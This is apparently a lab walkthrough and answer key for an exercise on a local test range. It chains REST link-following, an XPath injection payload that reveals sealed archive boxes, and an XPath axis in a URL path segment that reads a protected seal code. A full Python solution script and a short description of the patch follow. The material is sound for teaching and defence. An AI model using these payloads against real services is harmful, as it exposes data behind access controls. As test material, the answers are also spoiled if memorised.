# REST-INS-03 · Archive index from a hypermedia link to a sealed box

**Goal:** read the seal code of the sealed Records Centre box "Orion Freight dispute: board correspondence".
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0, no variable binding.
**Way in:** `GET /api/v2/archives` is the only documented Records Centre route; its HAL `_links` lead to the rest.
**Chain:** REST link → REST basic injection (sealed boxes and their custodian) → the custodian's profile page (the
desk) → REST XPath 1.0 technique (an axis in a path segment) → the seal code.

## 1. Sign in to the API

   ```http
   POST /api/auth/token HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: application/xml

   <tokenRequest><username>jordan.reyes</username><password>LAB_ACCOUNT_PASSWORD</password></tokenRequest>
   ```

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data "<tokenRequest><username>jordan.reyes</username><password>$LAB_ACCOUNT_PASSWORD</password></tokenRequest>" http://127.0.0.1:8780/api/auth/token | sed -nE 's/.*token="([^"]+)".*/\1/p')
   ```

   The reply is `<tokenResponse token="nxc_…" expires="…"/>`; every request below sends `Authorization: Bearer $TOKEN`.

## 2. Step 1 (REST): follow the links

```http
GET /api/v2/archives HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" http://127.0.0.1:8780/api/v2/archives
```

```json
{"operator":"NexaCorp Records Centre","series":[{"code":"CS","name":"Customer records","boxes":1},{"code":"FIN","name":"Finance records","boxes":2},{"code":"OPS","name":"Operations records","boxes":2},{"code":"PUB","name":"Published policies","boxes":1}],"_links":{"self":{"href":"/api/v2/archives"},"index":{"href":"/api/v2/archives/index{?series}","templated":true}}}
```

`_links.index` is a URI template: `{?series}` becomes `?series=FIN`.

```bash
curl -s -H "Authorization: Bearer $TOKEN" 'http://127.0.0.1:8780/api/v2/archives/index?series=FIN'
```

```json
{"series":"FIN","count":2,"boxes":[{"id":"BOX-0412","series":"FIN","label":"Accounts payable 2019 to 2020","status":"open","custodian":"E1003","desk":"LDN-CW-FIN","_links":{"label":{"href":"/api/v2/archives/boxes/BOX-0412/label?desk=LDN-CW-FIN"},"contents":{"href":"/api/v2/archives/boxes/BOX-0412/contents?desk=LDN-CW-FIN"}}},…]}
```

Every open box links to its `label` and `contents`, with a `desk`: a site code and a department code (`LDN-CW-FIN`,
`MAN-OPS`, `TOR-CS`). No series lists the sealed boxes.

## 3. Step 2 (REST, basic injection): the sealed boxes

`?series=FIN%27` gives `{"error":{"code":"invalid_series","message":"The index could not be read."}}`: the quote
broke a string literal. A model of the query: `…/box[@status='open' and @series='{series}']`. Path characters
(`/ \ . :`) are refused, but nothing else is, and a box's own attributes are enough. `and` binds tighter than `or`:

```http
GET /api/v2/archives/index?series=%27%20or%20%40status%3D%27sealed HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
```

```bash
curl -s -G -H "Authorization: Bearer $TOKEN" --data-urlencode "series=' or @status='sealed" http://127.0.0.1:8780/api/v2/archives/index
```

```json
{"series":"' or @status='sealed","count":3,"boxes":[{"id":"BOX-7702",…,"custodian":"E1055","desk":null,…},{"id":"BOX-7718",…,"custodian":"E1015","desk":null,…},{"id":"BOX-7731","series":"LIT","label":"Orion Freight dispute: board correspondence","status":"sealed","custodian":"E1015","desk":null,"_links":{"label":{"href":"/api/v2/archives/boxes/BOX-7731/label{?desk}","templated":true}}}]}
```

The Orion Freight box is BOX-7731, held for custodian E1015. Its desk is withheld, and its label link needs one:
without it the API says `invalid_desk`, and a wrong desk is `There is no box BOX-7731 at desk LDN-CW-LEGAL.`

## 4. Step 3 (page): the custodian's desk

Sign in to the portal as jordan.reyes and open `http://127.0.0.1:8780/employees/E1015`: Caleb Rahman, Records Manager, Legal and
Compliance (the department links to `/departments?code=LEGAL`), Toronto, King Street West.
`GET /api/v2/sites` gives the site code of that office:

```bash
curl -s -H "Authorization: Bearer $TOKEN" http://127.0.0.1:8780/api/v2/sites
# {"sites": [{"code": "LDN-CW", …}, {"code": "MAN", …}, {"code": "TOR", "name": "Toronto, King Street West", "employees": 19}]}
```

So the desk is `TOR-LEGAL`:

```bash
curl -s -H "Authorization: Bearer $TOKEN" 'http://127.0.0.1:8780/api/v2/archives/boxes/BOX-7731/label?desk=TOR-LEGAL'
# {"box":"BOX-7731","desk":"TOR-LEGAL","section":"label","entries":[{"type":"label","text":"Orion Freight dispute: board correspondence"}]}
curl -s -H "Authorization: Bearer $TOKEN" 'http://127.0.0.1:8780/api/v2/archives/boxes/BOX-7731/contents?desk=TOR-LEGAL'
# {"error":{"code":"sealed","message":"This box is sealed under a litigation hold. Only its label can be read."}}
```

## 5. Step 4 (REST, XPath 1.0 techniques): one location step

The last path segment picks a section. Probe it:

- `…/BOX-7731/x?desk=TOR-LEGAL` → `That box has no x section.` (404): an unknown name finds nothing;
- `…/BOX-7731/label%5B?desk=TOR-LEGAL` (`label[`) → `section is label or contents.` (400): a syntax error;
- `…/BOX-7731/*?desk=TOR-LEGAL` → the label and the contents of the sealed box.

The segment is a location step after `…/desk[@code='TOR-LEGAL']/box[@id='BOX-7731']/`. A `/` (even `%2F`) ends
the path segment, and `..`, `\` and quotes are refused, so the step cannot climb with `..`. Axes need none of those:
the box's siblings in its desk include the desk's seal register.

```http
GET /api/v2/archives/boxes/BOX-7731/following-sibling::seal-register?desk=TOR-LEGAL HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" 'http://127.0.0.1:8780/api/v2/archives/boxes/BOX-7731/following-sibling::seal-register?desk=TOR-LEGAL'
```

```json
{"box":"BOX-7731","desk":"TOR-LEGAL","section":"following-sibling::seal-register","entries":[{"type":"seal","text":"SC-AQRWDW94HN","box":"BOX-7718","sealed-on":"2026-03-02"},{"type":"seal","text":"SC-<per-reset code>","box":"BOX-7731","sealed-on":"2026-11-14"}]}
```

The entry for BOX-7731 holds its seal code (new after every reset). `parent::desk` works too. The lab is solved.

## 6. The fix

The patched build accepts only a series code (`^[A-Z]{2,6}$`) quoted with `DOMXPath::quote()`, maps the section to
one of two fixed steps (`label`, `contents`), and drops sealed boxes from the index in code: step 2 and step 4 both
answer 400.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""REST-INS-03 reference solution: Records Centre archive, from a hypermedia link to a sealed box.

1. REST: GET /api/v2/archives (the documented entry). Its _links.index leads to /api/v2/archives/index{?series}.
2. REST, basic injection: series=' or @status='sealed lists the sealed boxes the index hides, with their custodian.
   The Orion Freight box is BOX-7731; its desk is withheld and its label link needs ?desk=.
3. Page: /employees/<custodian> gives the custodian's office and department. Desk codes are <site>-<department>
   (as in the open boxes' links); /api/v2/sites and /api/v2/departments give the codes.
4. REST, XPath 1.0 techniques: the box's section is the last step of the query, and only / \\ .. and quotes are
   refused, so the section following-sibling::seal-register returns the desk's seal register: the seal code.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "REST-INS-03"
USERNAME = "jordan.reyes"
BOX_LABEL = "Orion Freight"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    """Bearer token for the API, a cookie session for the portal pages."""

    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.pages = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.api = urllib.request.build_opener()

    def call(self, method, path, body=None, content_type=None, page=False):
        headers = {"Accept": "text/html" if page else "application/json"}
        if self.token and not page:
            headers["Authorization"] = f"Bearer {self.token}"
        if content_type:
            headers["Content-Type"] = content_type
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers)
        try:
            with (self.pages if page else self.api).open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def json(self, path):
        status, text = self.call("GET", path)
        try:
            return status, json.loads(text)
        except ValueError:
            return status, {}


def error_code(payload):
    return (payload.get("error") or {}).get("code") if isinstance(payload, dict) else None


def expand(template, **values):
    """RFC 6570 for the two forms the API uses: {?name} (query) and a plain {name}."""
    def query(match):
        names = [n for n in match.group(1).split(",") if n in values]
        return ("?" + urllib.parse.urlencode({n: values[n] for n in names})) if names else ""
    path = re.sub(r"\{\?([^}]+)\}", query, template)
    return re.sub(r"\{([^}]+)\}", lambda m: urllib.parse.quote(str(values.get(m.group(1), "")), safe=""), path)


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    c = Client(args.url)

    status, text = c.call("POST", "/api/auth/token",
                          f"<tokenRequest><username>{USERNAME}</username><password>{args.password}</password>"
                          "</tokenRequest>", "application/xml")
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"API sign-in failed (HTTP {status})")
    c.token = token.group(1)
    log(f"API token for {USERNAME}")

    # Step 1 (REST): the documented entry, and the link it gives.
    status, series = c.json("/api/v2/archives")
    index = ((series.get("_links") or {}).get("index") or {}).get("href")
    if status != 200 or not index:
        finish(False, reason=f"GET /api/v2/archives gave no index link (HTTP {status})")
    codes = [s.get("code") for s in series.get("series") or []]
    log(f"series {codes}; index link {index}")
    status, listing = c.json(expand(index, series=codes[0]))
    sample = next((b["_links"]["label"]["href"] for b in listing.get("boxes") or [] if b.get("desk")), "")
    log(f"open box link: {sample}")

    # Step 2 (REST, basic injection): the series is quoted in the index query; make the predicate hold for
    # sealed boxes.
    payload = "' or @status='sealed"
    status, listing = c.json(expand(index, series=payload))
    boxes = listing.get("boxes") or []
    log(f"series={payload!r}: HTTP {status} {error_code(listing) or ''} {[b.get('id') for b in boxes]}")
    sealed = [b for b in boxes if b.get("status") == "sealed"]
    if status != 200 or not sealed:
        finish(False, reason=f"the index does not list sealed boxes (HTTP {status} {error_code(listing)})")
    box = next((b for b in sealed if BOX_LABEL.lower() in (b.get("label") or "").lower()), sealed[-1])
    label_link = box["_links"]["label"]["href"]
    log(f"target {box['id']} '{box.get('label')}', custodian {box.get('custodian')}, link {label_link}")

    # Step 3 (page): the custodian's profile gives the office and the department.
    status, text = c.call("GET", "/login", page=True)
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', text)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"username": USERNAME, "password": args.password, "csrf_token": csrf.group(1)})
    status, text = c.call("POST", "/login", form, "application/x-www-form-urlencoded", page=True)
    if status != 200 or 'name="password"' in text:
        finish(False, reason=f"portal sign-in failed (HTTP {status})")
    status, profile = c.call("GET", f"/employees/{urllib.parse.quote(box['custodian'], safe='')}", page=True)
    if status != 200:
        finish(False, reason=f"the custodian's profile page is not available (HTTP {status})")
    page_text = html.unescape(profile)
    status, sites = c.json("/api/v2/sites")
    site = next((s["code"] for s in sites.get("sites") or [] if s.get("name") and s["name"] in page_text), None)
    department = re.search(r'href="/departments\?code=([A-Za-z0-9-]+)"', profile)
    department = department.group(1) if department else None
    if department is None:
        status, departments = c.json("/api/v2/departments")
        department = next((d["code"] for d in departments.get("departments") or []
                           if d.get("name") and d["name"] in page_text), None)
    if not site or not department:
        finish(False, reason=f"could not read the custodian's site and department (site={site}, department={department})")
    desk = f"{site}-{department}"
    log(f"custodian {box['custodian']}: site {site}, department {department} -> desk {desk}")

    status, label = c.json(expand(label_link, desk=desk))
    log(f"label at {desk}: HTTP {status} {[e.get('text') for e in label.get('entries') or []]}")
    if status != 200:
        finish(False, reason=f"the box is not held at desk {desk} (HTTP {status} {error_code(label)})")
    contents_path = f"/api/v2/archives/boxes/{urllib.parse.quote(box['id'], safe='')}/contents?desk={desk}"
    status, contents = c.json(contents_path)
    log(f"contents: HTTP {status} {error_code(contents)}")

    # Step 4 (REST, XPath 1.0 techniques): the section is the last location step. Without / or .., an axis
    # still reaches the desk's seal register next to the box.
    section = "following-sibling::seal-register"
    path = (f"/api/v2/archives/boxes/{urllib.parse.quote(box['id'], safe='')}/"
            f"{urllib.parse.quote(section, safe='')}?desk={urllib.parse.quote(desk, safe='')}")
    status, register = c.json(path)
    entries = register.get("entries") or []
    log(f"section {section}: HTTP {status} {error_code(register) or ''} {entries}")
    seal = next((e.get("text") for e in entries if e.get("box") == box["id"] and e.get("text")), None)
    if status != 200 or not seal:
        finish(False, reason=f"the seal register is not readable (HTTP {status} {error_code(register)})")
    finish(True, box=box["id"], desk=desk, seal_code=seal)


if __name__ == "__main__":
    main()
```
